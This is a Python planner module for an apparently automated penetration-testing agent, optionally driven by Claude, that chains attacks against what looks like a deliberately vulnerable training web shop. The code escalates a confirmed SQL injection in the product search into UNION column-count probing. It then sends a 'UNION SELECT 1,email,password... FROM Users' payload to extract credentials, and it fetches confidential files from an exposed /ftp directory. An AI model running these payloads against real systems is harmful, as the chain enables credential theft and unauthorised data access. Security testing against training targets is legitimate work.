"""Planners decide the next probe.

Two implementations share one interface:

  * HeuristicPlanner — deterministic, no API key required. It seeds one probe
    per attack class and reacts to observations with real follow-ups (escalate a
    confirmed injection point into column discovery, then data exfiltration;
    enumerate files once a directory listing is found). This is what produces the
    recorded run in this repo.

  * LLMPlanner — hands the observation history and the tool catalog to Claude and
    lets the model choose the next action. Enabled with AGENT_PLANNER=llm and an
    ANTHROPIC_API_KEY. See llm.py and the README.

Both are intentionally bounded: the loop enforces a step budget.
"""

from __future__ import annotations

from .probes import Probe, seed_probes


class HeuristicPlanner:
    name = "heuristic"

    def __init__(self):
        self._queue: list[Probe] = seed_probes()
        self._exfil_enqueued = False
        self._cols_enqueued = False

    def next_action(self, history: list[dict]) -> Probe | None:
        return self._queue.pop(0) if self._queue else None

    def observe(self, probe: Probe, verdict: dict, resp) -> None:
        """React to a result by enqueuing adaptive follow-ups."""

        # 1) A confirmed UNION-able search → discover the column count.
        if probe.check == "search_sqli_error" and verdict.get("vulnerable") and not self._cols_enqueued:
            self._cols_enqueued = True
            for n in range(7, 13):
                cols = ",".join(str(i + 1) for i in range(n))
                self._queue.append(
                    Probe(
                        id=f"union-cols-{n}",
                        attack_class="sqli",
                        title=f"UNION column-count discovery (n={n})",
                        check="union_cols_match",
                        method="GET",
                        path="/rest/products/search",
                        query={"q": f"qwert')) UNION SELECT {cols} FROM Users--"},
                        severity="Info",
                        cwe="CWE-89",
                        note=f"Binary-probe the Users UNION column count (trying {n}).",
                        meta={"n": n},
                    )
                )

        # 2) The matching column count → exfiltrate credentials once.
        if probe.check == "union_cols_match" and verdict.get("matched") and not self._exfil_enqueued:
            self._exfil_enqueued = True
            n = probe.meta["n"]
            # email in col 2, password in col 3, everything else numeric filler.
            parts = ["1", "email", "password"] + [str(i) for i in range(4, n + 1)]
            cols = ",".join(parts)
            self._queue.insert(
                0,
                Probe(
                    id="union-exfil-users",
                    attack_class="sqli",
                    title="UNION SELECT credential exfiltration from Users",
                    check="search_union_exfil",
                    method="GET",
                    path="/rest/products/search",
                    query={"q": f"qwert')) UNION SELECT {cols} FROM Users--"},
                    severity="Critical",
                    cwe="CWE-89",
                    note=f"Column count is {n}; project email+password through the product shape.",
                    meta={"n": n},
                ),
            )

        # 3) A /ftp listing → pull a couple of named files as proof.
        if probe.check == "ftp_listing" and verdict.get("vulnerable"):
            for f in ("acquisitions.md", "legal.md"):
                if f in (verdict.get("extra", {}).get("files") or []):
                    self._queue.append(
                        Probe(
                            id=f"ftp-file-{f}",
                            attack_class="broken_access_control",
                            title=f"Download confidential file /ftp/{f}",
                            check="ftp_file",
                            method="GET",
                            path=f"/ftp/{f}",
                            severity="Medium",
                            cwe="CWE-200",
                            note=f"Confirm the listing is live by fetching {f}.",
                            meta={"file": f},
                        )
                    )
